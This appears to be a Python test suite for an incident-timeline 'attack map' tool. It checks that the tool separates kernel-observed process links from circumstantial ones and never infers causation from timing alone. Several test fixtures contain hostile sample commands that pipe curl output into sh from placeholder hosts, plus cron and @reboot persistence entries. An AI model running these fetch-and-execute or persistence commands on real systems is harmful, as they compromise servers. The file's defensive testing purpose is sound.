"""
The attack map, and the ways a timeline tool invents history.

The failure mode here is not a crash. It is a convincing picture of an
intrusion that did not happen: a scanner hammering port 22 all day, a cron
job firing forty seconds later, and an arrow drawn between them. That arrow
is the output of the tool and it is a lie, and somebody takes a production
server offline because of it.

So most of these tests are about what the map must NOT claim.
"""
from __future__ import annotations

from datetime import datetime, timedelta, timezone

from app.reports.attack_map import build, PROXIMITY

T0 = datetime(2026, 9, 20, 3, 14, 0, tzinfo=timezone.utc)


def _ev(eid, etype, at, **payload):
    return {
        "id": eid,
        "event_type": etype,
        "observed_at": at,
        "subject": payload.get("comm") or payload.get("path") or "x",
        "payload": payload,
    }


def _map(events, title="Incident"):
    return build({"id": "i1", "title": title}, events)


# ---------------------------------------------------------------------------
# ordering and shape
# ---------------------------------------------------------------------------


def test_events_are_ordered_by_when_they_happened():
    m = _map([
        _ev(2, "cron_added", T0 + timedelta(seconds=30), owner="www-data", entry_id="c1"),
        _ev(1, "auth_success", T0, username="www-data", source_ip="203.0.113.7"),
    ])
    assert [n["id"] for n in m["nodes"]] == [1, 2]


def test_stages_are_reported_in_intrusion_order_not_alphabetical():
    m = _map([
        _ev(1, "port_opened", T0 + timedelta(seconds=3), proto="tcp", local_port=4444),
        _ev(2, "auth_success", T0, username="root", source_ip="203.0.113.7"),
    ])
    assert [s["key"] for s in m["stages"]] == ["access", "command_control"]


def test_an_event_with_no_timestamp_does_not_crash_the_map():
    m = _map([_ev(1, "file_changed", None, path="/etc/passwd")])
    assert m["nodes"][0]["at"] is None
    assert m["span_seconds"] is None


# ---------------------------------------------------------------------------
# the important part: what may and may not be claimed
# ---------------------------------------------------------------------------


def test_process_parentage_is_an_observed_link():
    """The kernel recorded this. It is not an inference and is drawn solidly."""
    m = _map([
        _ev(1, "process_exec", T0, comm="sh", argv="sh -c curl x | sh",
            pids=[100], username="www-data"),
        _ev(2, "process_exec", T0 + timedelta(seconds=1), comm="kworker",
            argv="/tmp/kworker", pids=[101], ppids=[100], username="www-data"),
    ])
    parent = [l for l in m["links"] if l["basis"] == "process_parent"]
    assert parent and parent[0]["kind"] == "observed"
    assert parent[0]["from"] == 1 and parent[0]["to"] == 2


def test_shared_account_is_circumstantial_and_says_so():
    m = _map([
        _ev(1, "auth_success", T0, username="deploy", source_ip="203.0.113.7"),
        _ev(2, "file_changed", T0 + timedelta(seconds=10), username="deploy",
            path="/var/www/html/index.php"),
    ])
    link = next(l for l in m["links"] if l["from"] == 1 and l["to"] == 2)
    assert link["kind"] == "circumstantial"
    assert link["basis"] == "same_account"


def test_unrelated_events_far_apart_are_not_linked():
    """
    The scanner-and-cron case. Two events on one server, nothing in common,
    an hour apart. A tool that draws an arrow here has invented a break-in.
    """
    m = _map([
        _ev(1, "auth_failure", T0, username="admin", source_ip="203.0.113.9",
            repeat_count=800),
        _ev(2, "cron_added", T0 + timedelta(hours=1), owner="root", entry_id="c9"),
    ])
    assert m["links"] == []


def test_proximity_alone_never_creates_a_link():
    """
    One second apart, same server, and nothing else in common. Time alone is
    not a relationship — it is the thing that makes a busy server look like
    a conspiracy.
    """
    m = _map([
        _ev(1, "auth_failure", T0, username="admin", source_ip="198.51.100.1"),
        _ev(2, "port_opened", T0 + timedelta(seconds=1), proto="tcp",
            local_port=8080, comm="node"),
    ])
    assert m["links"] == []


def test_an_observed_link_is_not_downgraded_by_a_circumstantial_one():
    """
    Two events sharing both a parent pid and an account must be reported as
    observed. Letting the weaker basis win would understate what is known.
    """
    m = _map([
        _ev(1, "process_exec", T0, comm="sh", pids=[100], username="www-data"),
        _ev(2, "process_exec", T0 + timedelta(seconds=1), comm="x", pids=[101],
            ppids=[100], username="www-data"),
    ])
    assert [l["kind"] for l in m["links"]] == ["observed"]


def test_a_map_with_only_circumstantial_links_says_so_plainly():
    m = _map([
        _ev(1, "auth_success", T0, username="deploy", source_ip="203.0.113.7"),
        _ev(2, "file_changed", T0 + timedelta(seconds=5), username="deploy",
            path="/var/www/html/x.php"),
    ])
    assert m["observed_links"] == 0
    assert "circumstantial" in m["confidence_note"]
    assert "not what caused what" in m["confidence_note"]


def test_a_map_with_no_links_refuses_to_call_itself_a_sequence():
    m = _map([
        _ev(1, "auth_failure", T0, username="a", source_ip="198.51.100.1"),
        _ev(2, "port_opened", T0 + timedelta(hours=2), proto="tcp", local_port=9),
    ])
    assert "a list, not a sequence" in m["confidence_note"]


def test_a_fully_observed_map_claims_what_it_has_earned():
    m = _map([
        _ev(1, "process_exec", T0, comm="sh", pids=[100]),
        _ev(2, "process_exec", T0 + timedelta(seconds=1), comm="x", pids=[101],
            ppids=[100]),
    ])
    assert m["circumstantial_links"] == 0
    assert "not a reconstruction" in m["confidence_note"]


def test_the_proximity_window_is_short_enough_to_mean_something():
    """
    Hardcoded on purpose. The first version of this test computed its
    boundary as `PROXIMITY + 1s`, which reads the constant it is supposed to
    be checking — so widening the window to an hour kept the test green. A
    test that moves with the value it guards is decoration.

    Ten minutes is not a boundary anyone should be able to cross quietly:
    on a server where cron fires every minute and a scanner runs all day,
    a window that wide correlates everything with everything.
    """
    assert PROXIMITY <= timedelta(minutes=5), (
        "a wide proximity window turns an ordinary busy server into a "
        "convincing-looking intrusion"
    )

    m = _map([
        _ev(1, "auth_success", T0, username="deploy", source_ip="1.2.3.4"),
        _ev(2, "file_changed", T0 + timedelta(minutes=10), username="deploy",
            path="/x"),
    ])
    assert m["links"] == [], "ten minutes apart is not a relationship"


# ---------------------------------------------------------------------------
# gaps: what the map cannot show
# ---------------------------------------------------------------------------


def test_circumstantial_links_do_not_fan_out_quadratically():
    """
    Five events under one account produced ten "may be related" links in the
    first version — every pair within the window. The claim being made is
    only ever "these happened close together under one account", and made
    once per event it is informative; made ten times it is a dense web of
    arrows that buries the two links which were actually recorded.

    At most one circumstantial link per event, to the nearest thing before it.
    """
    events = [
        _ev(i, "file_changed", T0 + timedelta(seconds=i * 2),
            username="www-data", path=f"/var/www/html/{i}.php")
        for i in range(1, 6)
    ]
    m = _map(events)
    per_target: dict[int, int] = {}
    for link in m["links"]:
        if link["kind"] == "circumstantial":
            per_target[link["to"]] = per_target.get(link["to"], 0) + 1
    assert per_target, "the events should still be linked at all"
    assert max(per_target.values()) == 1


def test_an_event_already_explained_by_parentage_gets_no_guess_attached():
    """
    If the kernel recorded where a process came from, adding "and it was also
    under the same account as that other thing" is noise attached to a fact.
    """
    m = _map([
        _ev(1, "process_exec", T0, comm="sh", pids=[100], username="deploy"),
        _ev(2, "process_exec", T0 + timedelta(seconds=1), comm="x", pids=[101],
            ppids=[100], username="deploy"),
    ])
    into_2 = [l for l in m["links"] if l["to"] == 2]
    assert len(into_2) == 1
    assert into_2[0]["kind"] == "observed"


def test_execution_with_no_recorded_access_is_declared_a_gap():
    """
    The most common real shape: a web application was exploited, so there is
    no login anywhere. A timeline that starts at "code ran" looks complete
    and is missing the only question the client will ask.
    """
    m = _map([_ev(1, "process_exec", T0, comm="sh", argv="sh -c curl x | sh", pids=[1])])
    assert any("how the server was reached" in g for g in m["gaps"])


def test_short_lived_events_carry_their_own_warning():
    m = _map([_ev(1, "process_exec", T0, comm="x", argv="/tmp/x", pids=[1])])
    assert any("will not appear in `ps`" in g for g in m["gaps"])
    assert m["nodes"][0]["transient"] is True


def test_persistence_without_execution_points_at_the_blind_spot():
    m = _map([
        _ev(1, "cron_added", T0, owner="root", entry_id="c1",
            content="* * * * * curl http://x | sh"),
    ])
    assert any("short-lived process monitoring is off" in g for g in m["gaps"])


def test_a_complete_chain_produces_no_spurious_gap_about_access():
    m = _map([
        _ev(1, "auth_success", T0, username="deploy", source_ip="203.0.113.7"),
        _ev(2, "process_exec", T0 + timedelta(seconds=4), comm="sh",
            argv="sh -c x", pids=[100], username="deploy"),
    ])
    assert not any("how the server was reached" in g for g in m["gaps"])


# ---------------------------------------------------------------------------
# determinism
# ---------------------------------------------------------------------------


def test_the_same_evidence_produces_the_same_map_every_time():
    """
    This is the reason it is not a model call. A report a client may forward
    to an insurer has to say the same thing twice.
    """
    events = [
        _ev(1, "auth_success", T0, username="deploy", source_ip="203.0.113.7"),
        _ev(2, "process_exec", T0 + timedelta(seconds=2), comm="sh", pids=[100],
            argv="sh -c curl http://198.51.100.9/x | sh", username="deploy"),
        _ev(3, "process_exec", T0 + timedelta(seconds=3), comm="kworker", pids=[101],
            ppids=[100], argv="/tmp/.x/kworker", username="deploy"),
        _ev(4, "cron_added", T0 + timedelta(seconds=9), owner="deploy",
            entry_id="c1", content="@reboot /tmp/.x/kworker"),
    ]
    first = _map(events)
    second = _map(list(reversed(events)))
    assert first == second


def test_repeated_events_about_one_file_form_a_chain_not_a_web():
    """
    Found on a real incident: five openlitespeed events produced a node
    carrying "both concern openlitespeed" five times over, because every
    earlier occurrence linked to every later one. The repetition buried the
    parentage links — the only ones the kernel actually recorded — under a
    claim that had already been made.

    Each occurrence links to the nearest earlier one. Same information, in a
    chain somebody can read.
    """
    events = [
        _ev(i, "file_changed", T0 + timedelta(seconds=i * 10),
            path="/usr/local/lsws/bin/openlitespeed", username="root")
        for i in range(1, 6)
    ]
    m = _map(events)

    same_path = [l for l in m["links"] if l["basis"] == "same_path"]
    assert len(same_path) == 4, "a chain of five is four links, not ten"

    per_target: dict[int, int] = {}
    for l in same_path:
        per_target[l["to"]] = per_target.get(l["to"], 0) + 1
    assert max(per_target.values()) == 1, "no event repeats the same claim"


def test_a_parent_spawning_several_children_still_links_to_each():
    """
    The counterpart. Deduplicating by target must not collapse genuine
    parentage: one parent, three children, three distinct links.
    """
    events = [
        _ev(1, "process_exec", T0, comm="sh", pids=[100], username="root"),
        _ev(2, "process_exec", T0 + timedelta(seconds=1), comm="a",
            pids=[101], ppids=[100], username="root"),
        _ev(3, "process_exec", T0 + timedelta(seconds=2), comm="b",
            pids=[102], ppids=[100], username="root"),
        _ev(4, "process_exec", T0 + timedelta(seconds=3), comm="c",
            pids=[103], ppids=[100], username="root"),
    ]
    m = _map(events)
    parent = [l for l in m["links"] if l["basis"] == "process_parent"]
    assert len(parent) == 3
    assert {l["to"] for l in parent} == {2, 3, 4}


def test_cron_entries_repeating_also_chain():
    events = [
        _ev(i, "cron_modified", T0 + timedelta(seconds=i * 5),
            entry_id="c1", owner="root", content="* * * * * /usr/bin/cldiag")
        for i in range(1, 5)
    ]
    m = _map(events)
    same_cron = [l for l in m["links"] if l["basis"] == "same_cron_entry"]
    assert len(same_cron) == 3
